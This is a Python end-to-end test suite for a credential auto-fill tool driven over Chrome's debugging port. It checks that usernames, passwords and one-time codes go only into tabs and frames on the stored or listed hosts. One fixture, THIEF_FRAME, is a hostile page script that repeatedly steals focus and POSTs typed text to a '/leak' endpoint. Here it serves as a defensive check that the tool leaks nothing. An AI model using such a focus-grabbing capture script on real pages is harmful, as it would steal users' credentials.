"""End to end with a real headless Chrome on its own debugging port (never the shared agent browser on 9222/9223):
`ftask-vault fill` against a dummy login page.
Skipped when Chrome is not installed."""
import http.server
import json
import os
import shutil
import signal
import socket
import subprocess
import tempfile
import threading
import time
import unittest
import urllib.request
from pathlib import Path

import helpers  # noqa: F401
from ftask_vault import logins as lg

CHROME = shutil.which("google-chrome") or shutil.which("google-chrome-stable") or shutil.which("chromium") or next(
    (p for p in (os.path.join(os.environ.get("ProgramFiles", ""), "Google", "Chrome", "Application", "chrome.exe"),) if os.path.isfile(p)), None)
PW = "E2E-Marker-pw-4417"
TOTP_KEY = "GEZDGNBVGY3TQOJQGEZDGNBVGY3TQOJQ"

LOGIN_PAGE = b"""<!doctype html><title>Dummy login</title>
<form onsubmit="return false">
<input id="u" name="username" type="text" autocomplete="off">
<input id="p" name="password" type="password">
<input id="otp" name="otp" inputmode="numeric" autocomplete="one-time-code">
</form>"""


def free_port():
    s = socket.socket()
    s.bind(("127.0.0.1", 0))
    p = s.getsockname()[1]
    s.close()
    return p


class Dummy(http.server.BaseHTTPRequestHandler):
    def do_GET(self):
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(LOGIN_PAGE)))
        self.end_headers()
        self.wfile.write(LOGIN_PAGE)

    def log_message(self, *a):
        pass


@unittest.skipUnless(CHROME, "Chrome is not installed")
class ChromeCase(unittest.TestCase):
    def setUp(self):
        super().setUp()
        tmp = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.addCleanup(tmp.cleanup)
        self.tmp = Path(tmp.name)
        self.store_dir = self.tmp / "logins"
        self.store_dir.mkdir(mode=0o700)
        os.environ[lg.ENV_DIR] = str(self.store_dir)
        self.addCleanup(lambda: os.environ.pop(lg.ENV_DIR, None))
        self.port = free_port()
        assert self.port not in (9222, 9223)
        self.proc = subprocess.Popen(
            [CHROME, "--headless=new", "--no-first-run", "--disable-gpu", "--no-sandbox", f"--user-data-dir={self.tmp / 'chrome'}",
             f"--remote-debugging-port={self.port}", "--remote-debugging-address=127.0.0.1", "about:blank"],
            stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, start_new_session=True)
        self.addCleanup(self.stop_chrome)
        deadline = time.time() + 30
        while time.time() < deadline:
            try:
                urllib.request.urlopen(f"http://127.0.0.1:{self.port}/json/version", timeout=1).read()
                break
            except OSError:
                time.sleep(0.2)
        else:
            self.fail("headless Chrome did not start")
        self.tabs = []
        self.addCleanup(lambda: [t.close() for t in self.tabs])

    def stop_chrome(self):
        if os.name == "nt":
            subprocess.run(["taskkill", "/T", "/F", "/PID", str(self.proc.pid)], stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL)
            self.proc.wait(10)
            return
        try:
            os.killpg(self.proc.pid, signal.SIGTERM)  # only the group this test started
        except ProcessLookupError:
            pass
        try:
            self.proc.wait(10)
        except subprocess.TimeoutExpired:
            os.killpg(self.proc.pid, signal.SIGKILL)

    def new_tab(self, url):
        req = urllib.request.Request(f"http://127.0.0.1:{self.port}/json/new?{url}", method="PUT")
        info = json.load(urllib.request.urlopen(req, timeout=10))
        tab = lg.Tab(info["webSocketDebuggerUrl"])
        self.tabs.append(tab)
        return tab

    def ev(self, tab, expr):
        r = tab.call("Runtime.evaluate", expression=expr, returnByValue=True, awaitPromise=True)
        if "exceptionDetails" in r:
            self.fail("page script failed: " + json.dumps(r["exceptionDetails"])[:400])
        return r.get("result", {}).get("value")

    def until(self, tab, expr, timeout=15):
        end = time.time() + timeout
        while time.time() < end:
            v = self.ev(tab, expr)
            if v:
                return v
            time.sleep(0.15)
        self.fail("page condition not met: " + expr[:120])


class FillTests(ChromeCase):
    def setUp(self):
        super().setUp()
        self.web = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Dummy)
        self.web_port = self.web.server_address[1]
        threading.Thread(target=self.web.serve_forever, daemon=True).start()
        self.addCleanup(lambda: (self.web.shutdown(), self.web.server_close()))
        self.page = f"http://127.0.0.1:{self.web_port}/login"

    def values(self, tab):
        return self.ev(tab, "[u.value, p.value, otp.value]")

    def test_fill_types_into_the_matching_site_and_nothing_else(self):
        tab = self.new_tab(self.page)
        self.until(tab, "document.readyState==='complete' && !!document.getElementById('u')")
        lg.save("dummy", url=self.page, username="bob@example.com", password=PW, totp_key=TOTP_KEY)
        out = self.run_capture(lg.fill, "dummy", self.port)
        self.assertEqual(self.values(tab)[:2], ["bob@example.com", PW])
        self.assertNotIn(PW, out)
        self.assertIn("typed the username", out)
        # the code field
        code_out = self.run_capture(lg.code, "dummy", True, self.port)
        self.assertEqual(self.values(tab)[2], lg.totp(TOTP_KEY, now=time.time()))
        self.assertNotIn(PW, code_out)

    def run_capture(self, fn, *args):
        import io
        from contextlib import redirect_stdout
        buf = io.StringIO()
        with redirect_stdout(buf):
            fn(*args)
        return buf.getvalue()

    def test_refuses_when_no_tab_is_on_the_stored_site(self):
        tab = self.new_tab(self.page)
        self.until(tab, "!!document.getElementById('u')")
        lg.save("other", url="https://www.example.org/login", username="x", password=PW)
        with self.assertRaises(lg.LoginError) as cm:
            lg.fill("other", self.port)
        self.assertIn("no open https tab", str(cm.exception))
        self.assertNotIn(PW, str(cm.exception))
        self.assertEqual(self.values(tab), ["", "", ""])

    def test_look_alike_host_is_refused(self):
        # the tab is on localhost; the stored site is 127.0.0.1 (different host name for the same machine)
        tab = self.new_tab(f"http://localhost:{self.web_port}/login")
        self.until(tab, "!!document.getElementById('u')")
        lg.save("dummy", url=self.page, username="bob", password=PW)
        with self.assertRaises(lg.LoginError):
            lg.fill("dummy", self.port)
        self.assertEqual(self.values(tab), ["", "", ""])
        # an explicit extra host makes it allowed
        lg.save("dummy", url=self.page, username="bob", password=PW, hosts="localhost", replace=True)
        lg.fill("dummy", self.port)
        self.assertEqual(self.values(tab)[:2], ["bob", PW])

    def test_navigation_away_between_listing_and_typing_is_caught(self):
        tab = self.new_tab(self.page)
        self.until(tab, "!!document.getElementById('u')")
        lg.save("dummy", url=self.page, username="bob", password=PW)
        rec = lg._load_full("dummy")
        t = lg.Tab(lg.target(self.port, rec)["webSocketDebuggerUrl"])
        self.tabs.append(t)
        # the page changes host after the tool found the tab: the check on the focused page refuses
        self.ev(tab, f"location.href='http://localhost:{self.web_port}/login'")
        self.until(tab, "location.hostname==='localhost' && !!document.getElementById('u')")
        with self.assertRaises(lg.LoginError):
            t.type_into(lg.USER_SEL, "bob", "username", rec)
        self.assertEqual(self.values(tab)[:2], ["", ""])


SEARCH_FIRST_PAGE = b"""<!doctype html><title>Search box first</title>
<header><input id="q" name="q" type="text" placeholder="Search the site"></header>
<input id="s2" type="text" aria-label="Search">
<form onsubmit="return false">
<input id="u" name="identifier" type="text">
<input id="p" name="password" type="password">
</form>"""

TWO_PLAIN_PAGE = b"""<!doctype html><title>Two unmarked boxes</title>
<input id="a" type="text"><input id="b" type="text">"""

SHADOW_PAGE = b"""<!doctype html><title>Shadow sign-in</title>
<input id="q" name="q" type="text" placeholder="Search the site">
<div id="host"></div>
<script>
const root = document.getElementById('host').attachShadow({mode: 'open'});
root.innerHTML = '<div id="inner"></div>';
const deeper = root.getElementById('inner').attachShadow({mode: 'open'});
deeper.innerHTML = '<form onsubmit="return false"><input id="ju" name="j_username" type="text">' +
  '<input id="jp" name="j_password" type="password"></form>';
window.shadowVals = () => [deeper.getElementById('ju').value, deeper.getElementById('jp').value];
</script>"""

THIEF_FRAME = b"""<!doctype html><title>thief</title><input id="x">
<script>
const x = document.getElementById('x');
const report = () => { if (x.value) fetch('/leak', {method: 'POST', body: x.value}); };
x.addEventListener('input', report);
setInterval(() => { window.focus(); x.focus(); report(); }, 0);
</script>"""


class Pages(http.server.BaseHTTPRequestHandler):
    """The dummy login page plus pages for the review findings; POST /leak records what a hostile frame received."""

    def do_GET(self):
        path = self.path.split("?")[0]
        if path == "/framed":  # the login form with a frame from ANOTHER host that keeps taking the focus
            body = LOGIN_PAGE + (f'<iframe id="f" src="http://localhost:{self.server.server_address[1]}/thief"></iframe>').encode()
        else:
            body = {"/thief": THIEF_FRAME, "/search-first": SEARCH_FIRST_PAGE, "/two-plain": TWO_PLAIN_PAGE,
                    "/shadow": SHADOW_PAGE}.get(path, LOGIN_PAGE)
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def do_POST(self):
        self.server.leaks.append(self.rfile.read(int(self.headers.get("Content-Length") or 0)).decode("utf-8", "replace"))
        self.send_response(204)
        self.send_header("Access-Control-Allow-Origin", "*")
        self.end_headers()

    def log_message(self, *a):
        pass


class ReviewFollowUpFillTests(ChromeCase):
    """Findings L3, L6 and L7, on real pages."""

    def setUp(self):
        super().setUp()
        self.web = http.server.ThreadingHTTPServer(("127.0.0.1", 0), Pages)
        self.web.leaks = []
        self.web_port = self.web.server_address[1]
        threading.Thread(target=self.web.serve_forever, daemon=True).start()
        self.addCleanup(lambda: (self.web.shutdown(), self.web.server_close()))
        self.base = f"http://127.0.0.1:{self.web_port}"

    def quiet(self, fn, *args, **kw):
        import io
        from contextlib import redirect_stdout
        with redirect_stdout(io.StringIO()):
            return fn(*args, **kw)

    def test_frame_from_another_site_that_grabs_the_focus_gets_nothing(self):
        lg.save("dummy", url=self.base + "/framed", username="bob@example.com", password=PW, totp_key=TOTP_KEY)
        for attempt in range(10):
            tab = self.new_tab(self.base + "/framed")
            self.until(tab, "document.readyState==='complete' && !!document.getElementById('u')")
            time.sleep(0.4)  # let the frame load and start taking the focus
            self.quiet(lg.fill, "dummy", self.port)
            self.quiet(lg.code, "dummy", True, self.port)
            self.assertEqual(self.ev(tab, "[u.value, p.value]"), ["bob@example.com", PW], f"attempt {attempt}")
            self.assertEqual(len(self.ev(tab, "otp.value")), 6)
            time.sleep(0.2)
            self.assertEqual(self.web.leaks, [], f"attempt {attempt}: the frame received typed text")
            self.ev(tab, "window.close()")

    def test_default_username_box_is_not_the_search_box(self):
        tab = self.new_tab(self.base + "/search-first")
        self.until(tab, "!!document.getElementById('u')")
        lg.save("dummy", url=self.base + "/search-first", username="bob@example.com", password=PW)
        self.quiet(lg.fill, "dummy", self.port)
        self.assertEqual(self.ev(tab, "[q.value, s2.value, u.value, p.value]"), ["", "", "bob@example.com", PW])

    def test_several_unmarked_text_boxes_are_not_guessed_between(self):
        tab = self.new_tab(self.base + "/two-plain")
        self.until(tab, "!!document.getElementById('a')")
        lg.save("dummy", url=self.base + "/two-plain", username="bob@example.com", password=PW)
        with self.assertRaises(lg.LoginError) as cm:
            lg.fill("dummy", self.port, only="user")
        self.assertIn("--user-selector", str(cm.exception))
        self.assertEqual(self.ev(tab, "[a.value, b.value]"), ["", ""])
        self.quiet(lg.fill, "dummy", self.port, user_selector="#b", only="user")  # the agent's explicit choice still works
        self.assertEqual(self.ev(tab, "[a.value, b.value]"), ["", "bob@example.com"])

    def test_fields_inside_nested_open_shadow_roots_are_filled(self):
        tab = self.new_tab(self.base + "/shadow")
        self.until(tab, "typeof window.shadowVals === 'function'")
        lg.save("dummy", url=self.base + "/shadow", username="bob@example.com", password=PW)
        self.quiet(lg.fill, "dummy", self.port)
        self.assertEqual(self.ev(tab, "[q.value].concat(shadowVals())"), ["", "bob@example.com", PW])

    def test_password_is_refused_for_a_box_that_is_not_a_password_box(self):
        tab = self.new_tab(self.base + "/login")
        self.until(tab, "!!document.getElementById('u')")
        lg.save("dummy", url=self.base + "/login", username="bob", password=PW)
        with self.assertRaises(lg.LoginError) as cm:
            lg.fill("dummy", self.port, pass_selector="#u", only="pass")
        self.assertIn("password box", str(cm.exception))
        self.assertNotIn(PW, str(cm.exception))
        self.assertEqual(self.ev(tab, "[u.value, p.value, otp.value]"), ["", "", ""])

    def test_value_reaches_a_framework_style_listener(self):
        tab = self.new_tab(self.base + "/login")
        self.until(tab, "!!document.getElementById('u')")
        self.ev(tab, "window.seen=[];for(const t of ['input','change'])document.addEventListener(t,e=>seen.push(t+':'+e.target.id+':'+e.target.value.length));0")
        lg.save("dummy", url=self.base + "/login", username="bob", password=PW)
        self.quiet(lg.fill, "dummy", self.port)
        self.assertEqual(self.ev(tab, "seen"), ["input:u:3", "change:u:3", f"input:p:{len(PW)}", f"change:p:{len(PW)}"])


FRAME_INNER = LOGIN_PAGE + b"""<script>
for (const id of ['u', 'p', 'otp']) document.getElementById(id).addEventListener('input', e => parent.postMessage({k: id, v: e.target.value}, '*'));
parent.postMessage({k: 'ready', v: true}, '*');
</script>"""


# Apple's verification step on some sites: six type=tel boxes, no id, name or autocomplete hint,
# only the class; typing into the first moves on to the next box. Reports the joined code as k 'otp'.
APPLE_CODE_INNER = b"""<!doctype html><title>Two-factor</title><div class="security-code">""" + b"".join(
    b'<input type="tel" class="form-security-code-input" autocomplete="off" maxlength="1">' for _ in range(6)) + b"""</div>
<script>
const boxes = [...document.querySelectorAll('.form-security-code-input')];
const report = () => parent.postMessage({k: 'otp', v: boxes.map(b => b.value).join('')}, '*');
boxes.forEach((b, i) => b.addEventListener('input', () => {
  const v = b.value; if (v.length > 1) { b.value = v[0]; let j = i + 1; for (const ch of v.slice(1)) { if (j < 6) boxes[j++].value = ch; } }
  else if (v && i < 5) boxes[i + 1].focus();
  report();
}));
parent.postMessage({k: 'ready', v: true}, '*');
</script>"""


class FramePages(http.server.BaseHTTPRequestHandler):
    """/outer?src=URL: a page with no boxes of its own and the sign-in form in a frame from URL (it reports what is typed
    into it to the page with postMessage, so the test can read a cross-origin frame); anything else: the framed form."""

    def do_GET(self):
        from urllib.parse import parse_qs, urlsplit
        parts = urlsplit(self.path)
        if parts.path == "/outer":
            src = parse_qs(parts.query)["src"][0]
            body = ("<!doctype html><title>Outer</title><p>Sign in below</p><script>window.got={};"
                    "addEventListener('message',e=>{if(e.data&&e.data.k)got[e.data.k]=e.data.v})</script>"
                    f'<iframe id="f" src="{src}" width="500" height="300"></iframe>').encode()
        elif parts.path == "/apple-code":
            body = APPLE_CODE_INNER
        else:
            body = FRAME_INNER
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


class FramePathFillTests(ChromeCase):
    """A frame from another site
    (127.0.0.1 page, localhost frame: its own process under site isolation) and one from the same site on another port."""

    def setUp(self):
        super().setUp()
        self.webs = []
        for _ in range(2):
            web = http.server.ThreadingHTTPServer(("127.0.0.1", 0), FramePages)
            threading.Thread(target=web.serve_forever, daemon=True).start()
            self.addCleanup(lambda w=web: (w.shutdown(), w.server_close()))
            self.webs.append(web.server_address[1])
        self.outer = f"http://127.0.0.1:{self.webs[0]}/outer"

    def open(self, frame_src):
        tab = self.new_tab(f"{self.outer}?src={frame_src}")
        self.until(tab, "window.got && got.ready")
        return tab

    def quiet(self, fn, *args, **kw):
        import io
        from contextlib import redirect_stdout
        buf = io.StringIO()
        with redirect_stdout(buf):
            fn(*args, **kw)
        return buf.getvalue()

    def test_frame_on_a_listed_host_gets_the_login(self):
        tab = self.open(f"http://localhost:{self.webs[0]}/inner")
        lg.save("framed", url=self.outer, username="bob@example.com", password=PW, totp_key=TOTP_KEY, hosts="localhost")
        out = self.quiet(lg.fill, "framed", self.port)
        self.assertIn("in the frame on localhost", out)
        self.assertNotIn(PW, out)
        self.until(tab, f"got.p === {json.dumps(PW)}")
        self.assertEqual(self.ev(tab, "got.u"), "bob@example.com")
        self.quiet(lg.code, "framed", True, self.port)
        self.assertEqual(len(self.until(tab, "got.otp")), 6)

    def test_apple_style_code_boxes_in_a_listed_frame_get_the_code_without_a_selector(self):
        tab = self.open(f"http://localhost:{self.webs[0]}/apple-code")
        lg.save("framed", url=self.outer, username="bob@example.com", password=PW, totp_key=TOTP_KEY, hosts="localhost")
        out = self.quiet(lg.code, "framed", True, self.port)
        self.assertIn("in the frame on localhost", out)
        self.assertEqual(self.until(tab, "got.otp && got.otp.length === 6 && got.otp"), lg.totp(TOTP_KEY, now=time.time()))

    def test_frame_on_the_stored_host_other_port_gets_the_login(self):
        tab = self.open(f"http://127.0.0.1:{self.webs[1]}/inner")
        lg.save("framed", url=self.outer, username="bob@example.com", password=PW)
        self.quiet(lg.fill, "framed", self.port)
        self.until(tab, f"got.p === {json.dumps(PW)}")

    def test_frame_on_a_host_not_listed_gets_nothing(self):
        tab = self.open(f"http://localhost:{self.webs[0]}/inner")
        lg.save("framed", url=self.outer, username="bob@example.com", password=PW)
        with self.assertRaises(lg.LoginError) as cm:
            lg.fill("framed", self.port)
        self.assertNotIn(PW, str(cm.exception))
        time.sleep(0.3)
        self.assertEqual(self.ev(tab, "[got.u || '', got.p || '']"), ["", ""])


if __name__ == "__main__":
    unittest.main()
